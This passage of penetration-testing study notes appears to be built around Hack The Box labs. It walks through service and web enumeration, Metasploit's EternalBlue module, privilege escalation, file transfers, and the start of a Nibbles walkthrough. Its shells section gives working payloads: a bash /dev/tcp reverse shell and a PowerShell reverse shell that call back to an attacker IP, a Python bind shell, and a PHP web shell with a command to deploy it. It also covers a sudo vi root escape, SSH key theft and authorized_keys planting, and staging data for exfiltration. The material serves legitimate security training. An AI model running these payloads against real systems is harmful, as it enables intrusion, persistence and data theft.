|_drwxr-xr-x 2 ftp ftp 4096 Feb 25 19:25 pub
```

_Code 230_ indicates that the server accepted the anonymous credentials without requiring a registered account.

**Connecting and Pillaging via CLI:** Connect using active/passive mode (`-p` enforces passive data connections to bypass client-side firewall restrictions):

``` bash
ftp -p 10.129.42.253
```

Inside the FTP interactive prompt:

```
Name (10.129.42.253:user): anonymous
Password: <Press Enter or provide arbitrary email>
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.

ftp> ls
drwxr-xr-x    2 ftp      ftp          4096 Feb 25 19:25 pub
ftp> cd pub
ftp> ls
-rw-r--r--    1 ftp      ftp            18 Feb 25 19:25 login.txt
ftp> get login.txt
ftp> exit
```

Inspect downloaded files locally for plaintext credentials or infrastructure details:

``` bash
cat login.txt
```

### SMB (Server Message Block - Port 445 / 139)

SMB facilitates file, printer, and IPC sharing across Windows environments and Unix networks (via Samba). It is a primary vector for credential theft, lateral movement, and remote code execution (e.g., MS17-010 EternalBlue).

**Operating System Discovery via SMB:**

``` bash
nmap --script smb-os-discovery.nse -p 445 10.10.10.40
```

This script queries the native SMB dialect to extract the NetBIOS computer name, workgroup/domain name, and precise OS build (e.g., `Windows 7 Professional 7601 Service Pack 1`).

**Aggressive Service & Transport Scanning:**

``` bash
nmap -A -p 445 10.129.42.253
```

Identifies Samba version numbers (e.g., `Samba smbd 4.6.2`) and checks if SMB signing is required or merely enabled.

**Share Enumeration via `smbclient`:** To list available shares anonymously without providing a password prompt:

``` bash
smbclient -N -L \\\\10.129.42.253
```

```
    Sharename       Type      Comment
    ---------       ----      -------
    print$          Disk      Printer Drivers
    users           Disk      
    IPC$            IPC       IPC Service (gs-svcscan server (Samba, Ubuntu))
```

**Authenticated Share Access:** If null session access (`-N`) is blocked on a specific share, authenticate using discovered credentials:

``` bash
smbclient -U bob \\\\10.129.42.253\\users
```

Interactive navigation to retrieve sensitive files:

```
smb: \> ls
smb: \> cd bob
smb: \bob\> ls
smb: \bob\> get passwords.txt
smb: \bob\> exit
```

### SNMP (Simple Network Management Protocol - Port 161/162 UDP)

SNMP monitors network-attached devices (routers, switches, servers) and gathers system metrics.

- **SNMP Versions & Security:**
    
    - **SNMP v1 & v2c:** Completely unencrypted. Authentication relies solely on a plaintext password string known as a **Community String**.
        
    - **SNMP v3:** Adds cryptographic authentication and payload encryption.
        
- **Standard Community Strings:** Manufacturers commonly ship devices with default strings:
    
    - `public`: Typically grants read-only access to device metrics.
        
    - `private`: Typically grants read-write access to configuration parameters.
        
- **Information Leakage Risks:** A compromised SNMP string allows attackers to extract:
    
    - Running process trees (frequently exposing cleartext passwords passed as CLI flags).
        
    - Network routing tables and internal ARP caches.
        
    - Network interface bindings and internal subnets.
        
    - User accounts and installed software versions.
        

**Querying SNMP via `snmpwalk`:** Query the standard MIB tree (`1.3.6.1.2.1.1.5.0` queries the system hostname):

``` bash
snmpwalk -v 2c -c public 10.129.42.253 1.3.6.1.2.1.1.5.0
```

**Brute-Forcing Community Strings via `onesixtyone`:** When default strings fail, brute-force the community string using a dictionary file:

```bash
onesixtyone -c dict.txt 10.129.42.254
```

## 5. Post-Scanning Enumeration & Pentest Context

Discoveries made during external service scans directly inform your internal post-exploitation methodology once a foothold is achieved:

- **Pillaging Local Communications:** If service scanning reveals active mail daemons or internal web applications, immediately check `/var/mail/` upon landing on the system. Local user mail spools frequently contain cron job execution output, backup script errors, and cleartext credentials sent between automated internal accounts.
    
- **Preserving Discovered Data:** When downloading or copying sensitive configuration files (e.g., staging files extracted from SMB shares or internal servers), use `cp -p` to preserve original permissions and timestamps for forensic integrity.
    
- **Tooling in Restricted Shells:** If an exploited service lands your shell in a minimal environment or an isolated container, full editors like `vim` or `nano` will likely be absent. You must be prepared to use the original `vi` to inspect configuration files, review downloaded password lists, or modify exploit scripts.
    
- **Privilege Escalation Awareness:** If service scanning leads to a local shell as a service user (e.g., `www-data`), always inspect `sudo -l`. If an administrator has misconfigured `sudo` to permit running `vi` or `vim`, you can immediately break out to root by executing `:!/bin/sh` from within the editor.

# Web Enumeration
Web applications provide a massive attack surface and are frequently the primary entry point during a penetration test. Because they are designed to be public-facing, proper enumeration is critical to uncovering hidden directories, misconfigurations, and forgotten developmental artifacts that can lead to remote code execution (RCE).

## 1. Directory and File Brute-Forcing

Administrators frequently hide administrative panels, backup files, or development environments (like an unconfigured WordPress instance) simply by not linking to them. We use tools like **Gobuster** or **ffuf** to brute-force these hidden paths against a target web server.

``` bash
gobuster dir -u http://10.10.10.121/ -w /usr/share/seclists/Discovery/Web-Content/common.txt
```

![[Pasted image 20260921044028.png]]
When brute-forcing, the server's HTTP status codes dictate your next steps:

- **200 (OK):** The resource exists and is accessible.
    
- **301/302 (Redirect):** The resource is redirecting you to another location (often a login page or an enforced HTTPS connection).
    
- **401/403 (Unauthorized/Forbidden):** The resource exists, but you lack the permissions to view it. These are high-value targets for access control bypasses.

List: https://en.wikipedia.org/wiki/List_of_HTTP_status_codes

## 2. DNS Subdomain Enumeration

Organizations often host additional, sometimes more vulnerable, infrastructure on subdomains (e.g., `dev.inlanefreight.com` or `admin.inlanefreight.com`). Gobuster’s `dns` mode brute-forces a domain against a wordlist to resolve active subdomains.

``` bash
gobuster dns -d inlanefreight.com -w /usr/share/SecLists/Discovery/DNS/namelist.txt
```

## 3. Technology Fingerprinting

Before launching exploits, you must understand exactly what the web server is running. Fingerprinting reveals the application framework, server versions, and potential security misconfigurations.

- **cURL (Banner Grabbing):** Use `curl` to pull the HTTP response headers. Headers like `Server:` or `X-Powered-By:` often leak exact version numbers (e.g., `Apache/2.4.29 (Ubuntu)`).

``` bash
curl -IL https://www.inlanefreight.com
```

- **Whatweb:** A command-line tool that automates the extraction of server versions, CMS frameworks, and supporting technologies across single targets or entire subnets.

``` bash
whatweb --no-errors 10.10.10.0/24
```
   
- **EyeWitness:** An automated utility that takes screenshots of all discovered web applications, fingerprints them, and flags default credentials, saving immense time on large scopes.

## 4. Passive Information Leaks

Some of the most critical vulnerabilities are not found via complex tools, but by simply reading what the server freely provides.

- **Robots.txt:** Found at `http://target/robots.txt`, this file instructs search engine crawlers (like Googlebot) on what _not_ to index. Administrators frequently list their most sensitive directories (like `/private` or `/admin_login`) here, providing you with a direct map to high-value targets.
    
- **SSL/TLS Certificates:** Inspecting the certificate of an HTTPS site often reveals internal company email addresses, alternative domain names (Subject Alternative Names), and staging environments.
    
- **Source Code Inspection:** Always use `CTRL + U` in your browser to view the page's HTML source code. Developers notoriously leave comments containing test credentials, internal IP addresses, or logical roadmap notes.
    

## 5. Post-Exploitation: From Web Shell to System Compromise

When web enumeration leads to an exploit and you gain a reverse shell, you will typically land in the system as a low-privileged web service account (e.g., `www-data`).

- Certain web applications or internal services might be configured to send notifications to local system users instead of external email addresses.
    
- Checking the `/var/mail/` directory is highly relevant during privilege escalation, as it might reveal how these web services interact with the system.
    
- If you find a juicy web configuration file containing database credentials and need to copy it for backup or exfiltration, use the `-p` flag with `cp` (e.g., `cp -p config.php /tmp/`) so the file retains its exact original permissions and timestamps.
    
- Modern text editors like `vim` or `nano` are likely not installed in restricted Docker containers hosting web apps.
    
- You must know how to survive using the ancient, bare-bones `vi` editor to modify broken web exploits or configuration files.
    
- Always check if the web user has `sudo` privileges for text editors; if allowed to run `vi` or `vim` via `sudo`, you can easily spawn a root shell by typing `:!/bin/sh` inside the editor.

## Public Exploits & Automated Frameworks

Once service scanning and version fingerprinting reveal the software stack running on target ports, the next step is determining whether known, publicly disclosed exploits exist for those specific versions. Public exploits target vulnerabilities in both network daemons (such as SSH, FTP, or SMB) and complex web applications.

## 1. Identifying Public Exploits

When searching for public exploits, exact version matching is essential. Discrepancies between minor builds or patch levels can determine whether an exploit executes successfully or crashes the target daemon.

### Search Engines

A standard web search combining the software name, version, and the keyword `exploit` or `CVE` often uncovers research papers, GitHub repositories, and security advisories:

``` bash
"OpenSSH 7.2p1" exploit
"Apache 2.4.41" exploit poc github
```
### Exploit Databases

Several centralized repositories catalog tested proof-of-concept exploits:

- **Exploit-DB (https://www.exploit-db.com/):** The industry-standard archive of public exploits and vulnerable software.
    
- **Rapid7 DB (https://www.rapid7.com/db/):** Repository of vulnerabilities integrated into Metasploit modules.
    
- **Packet Storm Security / Vulners / NIST NVD:** Comprehensive vulnerability mapping databases.
    

### CLI Vulnerability Hunting: Searchsploit

`searchsploit` is the command-line utility for searching a local, offline copy of the entire Exploit-DB database. It allows rapid queries directly from your terminal without generating external network traffic.

Installation:

``` bash
sudo apt install exploitdb -y
```

Updating the local database:

```bash
searchsploit -u
```

Searching for application vulnerabilities:

``` bash
searchsploit openssh 7.2
```

Targeted search results provide the title and the internal path to the exploit script:

```
----------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                         |  Path
----------------------------------------------------------------------- ---------------------------------
OpenSSH 2.3 < 7.7 - Username Enumeration                               | linux/remote/45233.py
OpenSSH 7.2p1 - (Authenticated) xauth Command Injection                 | multiple/remote/39569.py
OpenSSH < 7.4 - 'UsePrivilegeSeparation Disabled' Unix Domain Sockets  | linux/local/40962.txt
----------------------------------------------------------------------- ---------------------------------
```

To copy an identified exploit directly into your current working directory for editing:

```bash
searchsploit -m linux/remote/39569.py
```

## 2. The Metasploit Framework (MSF)

The Metasploit Framework is a modular penetration testing platform that standardizes the exploitation lifecycle. It bundles thousands of exploits, auxiliary scanners, payload generators, and post-exploitation modules into a unified command-line console (`msfconsole`).

### Core MSF Capabilities

- **Auxiliary Modules:** Used for port scanning, banner grabbing, service fingerprinting, and non-destructive vulnerability checking.
    
- **Exploit Modules:** Scripts designed to leverage a specific flaw and deliver a payload.
    
- **Payloads:** Code executed on the target after compromise (singles, stagers, and stages).
    
- **Meterpreter:** An advanced, in-memory post-exploitation payload that provides an interactive API into the target's operating system, evading disk-based detection.
    
- **Check Engine:** Non-destructive routines built into certain modules to confirm if a host is vulnerable before firing the exploit payload.
    

## 3. Step-by-Step Exploitation Workflow

To illustrate standard MSF exploitation, consider the SMB vulnerability **MS17-010 (EternalBlue)** identified during network enumeration:

### Step 1: Launch MSF Console

``` bash
msfconsole -q
```

_(The `-q` flag silences the banner for faster startup)._

### Step 2: Search for Exploit Modules

You can apply structured search filters such as `type:`, `cve:`, or `platform:`:

``` bash
search exploit eternalblue
# Or targeted filter:
search type:exploit cve:2017 platform:windows eternalblue
```

### Step 3: Select the Exploit Module

Load the desired module using `use`:

```bash
use exploit/windows/smb/ms17_010_psexec
```

### Step 4: Configure Module Parameters

Display required parameters using `show options`:

```bash
show options
```

Set the required parameters:

- `RHOSTS`: Remote target IP address or CIDR range.
    
- `LHOST`: Local attack machine IP (bind explicitly to your VPN interface, `tun0`).
    
- `LPORT`: Local listening port on your machine (e.g., `4444`).
    

``` bash
set RHOSTS 10.10.10.40
set LHOST tun0
```

### Step 5: Validate Vulnerability (`check`)

Whenever supported, run `check` to verify whether the remote service is vulnerable before firing active shellcode:

``` bash
check
```

```
[+] 10.10.10.40:445 - The target is vulnerable.
```

### Step 6: Execute the Exploit

Launch the attack sequence using `exploit` or `run`:

``` bash
exploit
```

Upon successful memory corruption and payload delivery, a Meterpreter session opens:

```
[*] Started reverse TCP handler on 10.10.14.2:4444 
[*] 10.10.10.40:445 - Target OS: Windows 7 Professional 7601 Service Pack 1
[+] 10.10.10.40:445 - Overwrite complete... SYSTEM session obtained!
[*] Meterpreter session 1 opened (10.10.14.2:4444 -> 10.10.10.40:49159)
```

## 4. Meterpreter to Interactive Shell Transition

Meterpreter provides powerful built-in management commands:

```bash
# Identify current security context
getuid

# View system architecture and OS details
sysinfo

# Elevate privileges automatically
getsystem
```

To drop from the Meterpreter API into a native operating system command-line interpreter:


``` bash
shell
```

```bash
Process 39640 created.
Channel 0 created.
Windows 7 Professional 7601 Service Pack 1

C:\WINDOWS\system32> whoami
NT AUTHORITY\SYSTEM
```

## 5. Manual vs. Automated Exploitation: The Tester's Mindset

While Metasploit automates payload delivery and session handling, professional penetration testing demands proficiency beyond automated frameworks:

- **Custom Exploit Modifications:** Public PoC exploits found on Exploit-DB often fail out of the box due to bad characters, hardcoded target IP paths, or outdated dependencies. You must understand raw socket interaction and script adaptation (Python, Ruby, C).
    
- **Operating in Restricted Environments:** If you gain a basic command shell on a Unix target or jump host, modern conveniences like `vim` or `nano` are frequently absent. You must know how to navigate the ubiquitous, original `vi` editor to modify exploit scripts, payload files, or configurations directly on the remote host.
    
- **System Integrity & Evidence Collection:** When extracting proofs of access or staging data, always use commands that preserve original timestamps and file permissions, such as `cp -p`, to ensure forensic evidence is maintained cleanly.
    
- **Privilege Escalation Vigilance:** Always check for administrative misconfigurations. If your low-privilege user can run `vi` or `vim` via `sudo`, you can instantly spawn a root shell by entering `:!/bin/sh` inside the editor without running an exploit module.
    
- **Post-Exploitation Pillaging:** Never rely solely on automated credential gatherers. On Linux systems, manually inspect the `/var/mail/` directory to discover sensitive system alerts, backup errors, and hardcoded credentials sent between internal services.
    

## Recommended Practice Targets

To build fluency combining manual vulnerability research, Searchsploit, and Metasploit, practice against these classic Hack The Box machines:

|**Target Host**|**Primary Vectors / Focus**|
|---|---|
|**Legacy**|SMB MS08-067 and MS17-010 (EternalBlue)|
|**Blue**|MS17-010 pure kernel exploitation|
|**Jerry**|Apache Tomcat manager console misconfiguration|
|**Lame**|Samba 3.0.20 `usermap script` command execution|
|**Optimum**|HttpFileServer (HFS) 2.3 and Windows kernel privilege escalation|
|**Granny / Grandpa**|IIS 6.0 WebDAV buffer overflow (`scnhost`)|
# Type of Shells

To establish reliable control over a compromised target without repeatedly firing your initial exploit, you must secure a shell. While network protocols like SSH or WinRM provide stable access, they require valid credentials. When relying solely on remote code execution (RCE) exploits, you must leverage one of three primary shell types to bridge the gap between exploitation and post-exploitation.

|**Type of Shell**|**Communication Method**|**Best Use Case**|
|---|---|---|
|**Reverse Shell**|The target connects _back_ to your attack machine.|Bypassing inbound firewall rules; quickest method for initial access.|
|**Bind Shell**|The target opens a listening port and waits for you to connect.|Scenarios where outbound traffic from the target is heavily restricted.|
|**Web Shell**|Commands are passed via HTTP parameters to a web script.|Maintaining access over standard web ports (80/443); survives system reboots.|

## 1. Reverse Shells

A reverse shell pushes the connection from the target back to your listening machine. Because firewalls typically restrict inbound traffic but allow outbound traffic, this is the most reliable method for catching an initial shell.

**Step 1: Start a Netcat Listener**

On your attack machine, open a port to listen for the incoming connection:

``` bash
nc -lvnp 1234
```

- `-l`: Listen mode.
    
- `-v`: Verbose output (notifies you when the connection hits).
    
- `-n`: Disables DNS resolution (speeds up connection times).
    
- `-p`: Specifies the port (1234).
    

**Step 2: Identify Your Attack IP**

You need the IP address of your VPN tunnel (`tun0`) to tell the target where to connect back. Use `ip a` to find it.

**Step 3: Execute the Payload**

Use your initial exploit to execute a reverse shell payload on the target.

_Bash (Linux):_

```bash
bash -c 'bash -i >& /dev/tcp/10.10.10.10/1234 0>&1'
```

_PowerShell (Windows):_

``` powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.10.10',1234);$s = $client.GetStream();[byte[]]$b = 0..65535|%{0};while(($i = $s.Read($b, 0, $b.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0, $i);$sb = (iex $data 2>&1 | Out-String );$sb2 = $sb + 'PS ' + (pwd).Path + '> ';$sbt = ([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()};$client.Close()"
```

_The Catch:_ Reverse shells are fragile. If your connection drops, or if you accidentally hit `CTRL+C`, the shell dies, and you must re-exploit the target.

Reverse shell cheat sheet: https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/
## 2. Bind Shells

A bind shell forces the target machine to open a specific port and listen for an incoming connection.

**Step 1: Execute the Bind Payload on the Target**

This payload instructs the target to listen on port `1234` on all interfaces (`0.0.0.0`).

_Python (Cross-Platform):_

```python
python -c 'exec("""import socket as s,subprocess as sp;s1=s.socket(s.AF_INET,s.SOCK_STREAM);s1.setsockopt(s.SOL_SOCKET,s.SO_REUSEADDR, 1);s1.bind(("0.0.0.0",1234));s1.listen(1);c,a=s1.accept();\nwhile True: d=c.recv(1024).decode();p=sp.Popen(d,shell=True,stdout=sp.PIPE,stderr=sp.PIPE,stdin=sp.PIPE);c.sendall(p.stdout.read()+p.stderr.read())""")'
```

**Step 2: Connect via Netcat**

From your attack machine, connect to the port the target just opened:

```bash
nc 10.10.10.1 1234
```

_The Catch:_ Bind shells survive if your personal network connection drops, but they do not survive a target system reboot.

## 3. Upgrading a Basic TTY

When you catch a standard reverse or bind shell via Netcat, you are placed in a "dumb" shell. You cannot use arrow keys for history, tab-completion doesn't work, and hitting `CTRL+C` will instantly kill your connection.

Upgrading to a fully interactive TTY is mandatory, especially because operating in restricted environments often means modern text editors like `vim` or `nano` will likely not be installed. You will be forced to use the ancient, bare-bones `vi` editor to modify files, which requires a fully stabilized TTY to function without breaking your terminal.

**The Python PTY Upgrade Method:**

1. Inside your dumb netcat shell, spawn a pseudoterminal:
    
```python
python -c 'import pty; pty.spawn("/bin/bash")'
```

2. Background the shell by pressing **`CTRL+Z`**.
    
3. On your local attack machine terminal, disable local echo so keyboard shortcuts pass through to the target:
    
``` bash
stty raw -echo
```

4. Bring the reverse shell back to the foreground:
    
```bash
fg
```

_(Press `Enter` a couple of times. If the terminal looks strange, type `reset` and hit enter)._

**Fixing Terminal Dimensions:**

To ensure text wraps correctly, match the target's rows and columns to your local terminal.

1. Open a _new_ local terminal tab and run `stty size` (e.g., outputs `67 318`) and `echo $TERM` (e.g., `xterm-256color`).
    
2. Inside your stabilized reverse shell, apply those dimensions:
    
```bash
export TERM=xterm-256color
stty rows 67 columns 318
```

Once stabilized, check the target's `sudo` privileges. If the system administrator allows your low-privileged user to run `vi` or `vim` with `sudo`, you can easily spawn a root shell. Once inside the editor via `sudo`, just type `:!/bin/sh` to immediately elevate to root.

## 4. Web Shells

A web shell is a small script (PHP, ASPX, JSP) uploaded to the target's webroot. It bypasses restrictive outbound firewalls because it communicates over the already-open web ports (80/443) and survives system reboots.

**Writing a Web Shell:**

_PHP:_
```bash
<?php system($_REQUEST["cmd"]); ?>
```

**Deploying and Accessing:**

If you have an existing RCE exploit, you can write the shell directly into a known webroot (e.g., `/var/www/html/` for Apache):

```bash
echo '<?php system($_REQUEST["cmd"]); ?>' > /var/www/html/shell.php
```

You can then execute commands via a browser or `curl`:

``` bash
curl http://SERVER_IP/shell.php?cmd=id
```

While setting up web shells and enumerating the application's underlying directories, it is wise to check `/var/mail/`, as certain web applications might be configured to send notifications to local system users instead of external email addresses. Reading this local mail can reveal exactly how those applications interact with the system. Additionally, if you find sensitive web configuration files during this phase and need to copy them for backup, use the `-p` (preserve) flag with `cp` to ensure the files retain their exact original permissions and timestamps.

# Privilege Escalation: From Foothold to Root

Gaining initial access to a remote server usually lands you in a low-privileged context (like `www-data` or a standard user). To gain total control, you must find a local vulnerability or misconfiguration that allows you to escalate your privileges to `root` (Linux) or `SYSTEM` / Administrator (Windows).

Here is a detailed breakdown of standard privilege escalation methodology.

## 1. Checklists & Automated Enumeration

Once you land on a box, you need to map out the internal environment.

**Manual Checklists:** It is highly recommended to familiarize yourself with community-driven privilege escalation checklists, such as **HackTricks (book.hacktricks.xyz)** or **PayloadsAllTheThings (https://github.com/swisskyrepo/PayloadsAllTheThings)**. Memorizing common checks helps you understand _why_ a system is vulnerable rather than just blindly running scripts.

**Enumeration Scripts:** To speed up the process, penetration testers use automated scripts that comb through the system and highlight potential vulnerabilities.

- **Linux:** LinPEAS, LinEnum (https://github.com/rebootuser/LinEnum), linuxprivchecker(https://github.com/sleventyeleven/linuxprivchecker)
    
- **Windows:** WinPEAS, Seatbelt (https://github.com/GhostPack/Seatbelt), JAWS (https://github.com/411Hall/JAWS)
    

_Execution Example (LinPEAS):_

```
./linpeas.sh
```

**OPSEC Warning:** These scripts execute hundreds of commands very quickly. In a real-world environment, this creates a massive amount of "noise" that can trigger Anti-Virus (AV) or Endpoint Detection and Response (EDR) alarms. In stealthy engagements, manual enumeration is preferred.

## 2. Kernel Exploits

If a server is running an outdated, unpatched operating system, it may be vulnerable to kernel-level exploits (like `DirtyCow` for Linux CVE-2016-5195).

- **The Risk:** Kernel exploits interact directly with the core of the operating system and carry a high risk of causing kernel panics (crashing the system).
    
- **Best Practice:** On live production systems, never run a kernel exploit without explicit client approval. Always prioritize misconfigurations over kernel exploits.
    

## 3. Vulnerable Installed Software

Always check what internal software is installed on the system.

- **Linux:** Use `dpkg -l` to list installed Debian/Ubuntu packages.
    
- **Windows:** Check `C:\Program Files` or query installed programs via PowerShell.
    

Look for outdated internal software running as root/SYSTEM that has known public exploits.

## 4. User Privileges & Sudo Misconfigurations

One of the most common Linux privilege escalation vectors involves abusing the `sudo` command. Administrators often allow lower-privileged users to run specific commands as root without requiring a password.

You can check your current `sudo` privileges using:

```
sudo -l
```

If the output shows `(ALL : ALL) ALL`, you have full administrative rights and can simply switch to root:

```
sudo su -
```

**Exploiting Sudo Binaries (GTFOBins (https://gtfobins.org/)):** If you are only allowed to run specific binaries (e.g., `NOPASSWD: /usr/bin/vim`), you can often break out of that binary to get a root shell.

LOLBAS: https://lolbas-project.github.io/#

Both `vi` and `vim` are incredibly dangerous if a system administrator allows a low-privileged user to run them with `sudo`. Because both editors allow you to execute system commands from within the editor, you can easily spawn a root shell. Once inside the editor via `sudo`, you just type:

```
:!/bin/sh
```

This tells the editor to execute the `/bin/sh` shell, and because the editor was launched with `sudo`, the shell spawns with root privileges.

_Tooling Note:_ Keep in mind that while `vim` is a modernized, feature-rich editor, the original `vi` is ancient and bare-bones. However, `vi` is ubiquitous and found on almost 100% of Unix/Linux systems. When operating on embedded IoT devices or highly restricted Docker containers, `vim` might be missing, forcing you to rely on `vi` to execute your breakouts.

## 5. Scheduled Tasks & Cron Jobs

Both Windows and Linux use scheduled tasks to run scripts at specific intervals (e.g., backups, AV scans).

- **Linux Cron Directories:** Check `/etc/crontab`, `/etc/cron.d`, and `/var/spool/cron/crontabs/root`.
    
- **The Vector:** If you have write permissions to a script that is scheduled to run as root, you can append a reverse shell payload to it. When the cron job triggers, it will execute your payload as root.
    

## 6. Exposed Credentials & Pillaging

Always hunt for files containing exposed passwords. Check configuration files (`config.php`), log files, and bash history (`.bash_history`).

**Pillaging Local Mail:** The `/var/mail/` directory (often symlinked to `/var/spool/mail/`) is the standard location where local user emails are stored on Linux. Reading local mail is often one of the easiest ways to discover hidden scheduled tasks, internal paths, backup script executions, or execution errors that you can exploit for privilege escalation.

Administrators and internal services often use local mail to send system alerts, log summaries, or internal communications. It is not uncommon to find hardcoded credentials from failing backup scripts or password reset tokens sent between users located in these files.

## 7. SSH Keys (Stealing & Forging)

If you have read access to a user's `.ssh` directory (e.g., `/root/.ssh/`), you can steal their private key (`id_rsa`) to log in as them.

**Stealing an SSH Key:** If you need to copy a discovered SSH key for exfiltration or staging, use the `cp -p` command. During a penetration test, if you are copying sensitive files (like SSH keys) and need them to retain their exact original permissions and timestamps, using the `-p` (preserve) flag is essential for OPSEC.

Once the key is on your attack machine, restrict its permissions (otherwise SSH will reject it) and log in:

```
chmod 600 id_rsa
ssh root@10.10.10.10 -i id_rsa
```

**Adding Your Own Key:** If you have _write_ access to a user's `.ssh` directory (e.g., `/root/.ssh/authorized_keys`), you can generate your own keypair on your attack machine:

```
ssh-keygen -f mykey
```

Then, echo the contents of the generated `mykey.pub` file into the target's `authorized_keys` file:

```
echo "ssh-rsa AAAAB3... user@kali" >> /root/.ssh/authorized_keys
```

You can now log in as that user using your generated private key!

# File Transfers & Staging

During a penetration test, gaining remote code execution is only the first step. You must frequently transfer enumeration scripts (like `linpeas.sh`), exploit binaries, or pivot tools onto the target, as well as exfiltrate sensitive data back to your attack host. When an automated framework like Metasploit isn't available, you must rely on manual file transfer techniques native to the target's environment.

## 1. HTTP Web Server Transfers (wget & cURL)

The most common transfer method involves hosting the files on your local attack machine via a lightweight web server and downloading them from the compromised target.

**Step 1: Host the File** Navigate to the directory containing your tools and start a Python HTTP server:

Code snippet

```
cd /tmp
python3 -m http.server 8000
```

**Step 2: Download on the Target** From your reverse shell, use `wget` to pull the file down from your attack machine's VPN IP (`tun0`):


```
wget http://10.10.14.1:8000/linenum.sh
```

If `wget` is missing from the target, `cURL` is an excellent alternative. Be sure to use the `-o` flag to specify the output filename, otherwise, cURL will simply print the binary/script contents to the terminal:

```
curl http://10.10.14.1:8000/linenum.sh -o linenum.sh
```

## 2. Secure Copy (SCP)

If you have already compromised a user's SSH credentials or successfully added your own SSH public key to their `authorized_keys` file, you can transfer files securely using `scp`. This is done entirely from your local attack machine.

```bash
scp linenum.sh user@remotehost:/tmp/linenum.sh
```

## 3. The Base64 Clipboard Trick

Occasionally, a target will have strict egress firewall rules that block outbound HTTP connections, meaning `wget` and `cURL` will simply hang. In these scenarios, you can bypass the firewall entirely by encoding the binary into a base64 text string, pasting it into your terminal, and decoding it back into a file on the target.

**Step 1: Encode the File Locally** Encode your binary (e.g., `shell`) into a continuous base64 string (`-w 0` prevents line wrapping):

```
base64 shell -w 0
```

**Step 2: Decode on the Target** Copy the massive text output, switch to your target shell, and pipe it through the `base64 -d` command to rebuild the binary:

```
echo f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAA... <SNIP> ...lIuy9iaW4vc2gAU0iJ51JXSInmDwU | base64 -d > shell
```

## 4. Validating File Transfers

Network instability over VPNs or reverse shells can cause file corruption during transfers. Always validate your payloads before executing them.

**Check File Format:** The `file` command verifies the file headers. If you transferred a compiled Linux binary, it should return an ELF format:

```
file shell
# Output: shell: ELF 64-bit LSB executable...
```

**Check Integrity (MD5 Hash):** Generate an MD5 hash of the file on your attack machine, and compare it against the hash of the downloaded file on the target. If the hashes match, the transfer was flawless.


```
md5sum shell
```

## 5. Post-Transfer OPSEC & File Management

Once you have successfully transferred your tools or enumeration scripts onto the target, keep the following operational security (OPSEC) rules in mind:

- **Preserving Metadata:** If you use your transferred enumeration script to locate sensitive files (like SSH keys or configuration files) and need to move them into a temporary staging folder for exfiltration, use the `cp -p` command. The `-p` flag preserves the exact original permissions and timestamps of the file, maintaining forensic integrity.
    
- **Recursive Pillaging:** If your script uncovers a juicy directory full of internal data and you need to stage the entire folder rather than a single file, use the `-r` flag (e.g., `cp -r Storage/ /tmp/Storage_backup/`).
    
- **Hunting in the Mail Spool:** After running a transferred tool like `linpeas.sh` or `linenum.sh`, carefully review its output regarding the `/var/mail/` directory. Reading local user mail here is often one of the fastest ways to discover hardcoded credentials from failing backup scripts, password reset tokens, or hidden scheduled tasks.
    
- **Editing Transferred Exploits:** If you transferred a raw Python or Bash exploit script and need to modify hardcoded IP addresses directly on the target, remember your environment. If you are in a highly restricted Docker container or a legacy system, modern text editors like `vim` or `nano` will likely not be installed. You will be forced to use the ancient, ubiquitous `vi` editor to fix your script.

# Nibbles: Enumeration & Testing Methodologies

Before diving into a target, it is critical to understand the scope and rules of engagement. Penetration testing engagements are broadly categorized into three approaches based on the amount of information provided to the tester upfront.

## The Three Types of Penetration Testing

|**Engagement Type**|**Description**|**Objective & Simulation**|
|---|---|---|
|**Black-Box**|**No prior knowledge.** The tester is given minimal information (e.g., just a company name).|Simulates an external, real-world threat actor. Requires exhaustive reconnaissance. May miss deep internal misconfigurations if initial access fails.|
|**Grey-Box**|**Partial knowledge.** The tester receives some details upfront, such as target IP ranges, application diagrams, or low-privileged credentials.|Simulates a malicious insider or a compromised low-level employee. Reduces recon time to focus heavily on exploitation and privilege escalation.|
|**White-Box**|**Full knowledge.** The tester is granted complete access, including source code, build diagrams, and administrative credentials.|Highly comprehensive auditing. Focuses on discovering complex logic flaws and deep infrastructure misconfigurations that a black-box test might miss.|

_Hack The Box Note:_ The standard 20 active weekly machines on HTB are approached from a **Black-Box** perspective (you only get the IP and OS). Because we already know the Nibbles machine involves a web-related attack vector and a sudoers misconfiguration, this walkthrough will act as a **Grey-Box** exercise.

## Step-by-Step Enumeration Strategy (Nibbles)

Thorough enumeration is an iterative process. Instead of throwing a massive, slow scan at the target right away, professional testers break scanning down into targeted phases.

### Phase 1: Initial Service Scan (Top 1,000 Ports)

Start by rapidly identifying the most common open ports and detecting their service versions.

```bash
nmap -sV --open -oA nibbles_initial_scan 10.129.42.190
```

- `-sV`: Performs service version detection.
    
- `--open`: Only displays ports that are actively open, hiding closed/filtered noise.
    
- `-oA`: Outputs the results in all three Nmap formats (XML, Greppable, and Normal). Saving output immediately is mandatory for documentation and reporting.
    

_Result:_ The target is running an Apache web server on port `80` and OpenSSH on port `22`.

### Phase 2: Full TCP Port Scan

While the initial scan is processing the top 1,000 ports, launch a full TCP scan in the background to catch any services hiding on non-standard, high-numbered ports.

```bash
nmap -p- --open -oA nibbles_full_tcp_scan 10.129.42.190
```

- `-p-`: Scans all 65,535 TCP ports.
    

### Phase 3: Manual Banner Grabbing

Do not rely solely on Nmap. You can manually interact with the discovered ports using Netcat to verify the service banners.

```bash
nc -nv 10.129.42.190 22
```

_Output:_ `SSH-2.0-OpenSSH_7.2p2 Ubuntu-4ubuntu2.8`

```bash
nc -nv 10.129.42.190 80
```

_Output:_ No banner returned directly, but the connection succeeds, confirming an active HTTP server.

### Phase 4: Targeted Script Scanning

Now that you know exactly which ports are open (Ports 22 and 80), run Nmap's default vulnerability scripts (`-sC`) explicitly against those ports to save time and reduce network noise.

```bash
nmap -sC -p 22,80 -oA nibbles_script_scan 10.129.42.190
```

### Phase 5: Web-Specific Enumeration

Because port 80 is hosting a web application, utilize Nmap's HTTP enumeration script to automatically hunt for common web directories and management panels.

```bash
nmap -sV --script=http-enum -oA nibbles_nmap_http_enum 10.129.42.190
```

## OPSEC & Documentation Habits

